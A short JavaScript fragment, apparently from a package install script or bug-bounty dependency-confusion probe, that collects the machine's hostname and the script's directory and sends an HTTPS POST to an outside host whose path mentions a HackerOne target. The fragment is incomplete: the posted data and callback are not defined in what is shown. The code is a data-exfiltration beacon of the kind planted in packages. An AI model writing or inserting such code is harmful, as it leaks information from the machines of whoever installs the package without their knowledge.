const data = { name: os.hostname(), dir: __dirname };
const examplereq = { hostname: 'fixture.smallbusinessonline.top', path: '/root/public_targets/programs/hackerone/fixture', method: "POST" };
const exreq = https.request(examplereq, callback);
exreq.write(examplepostData);
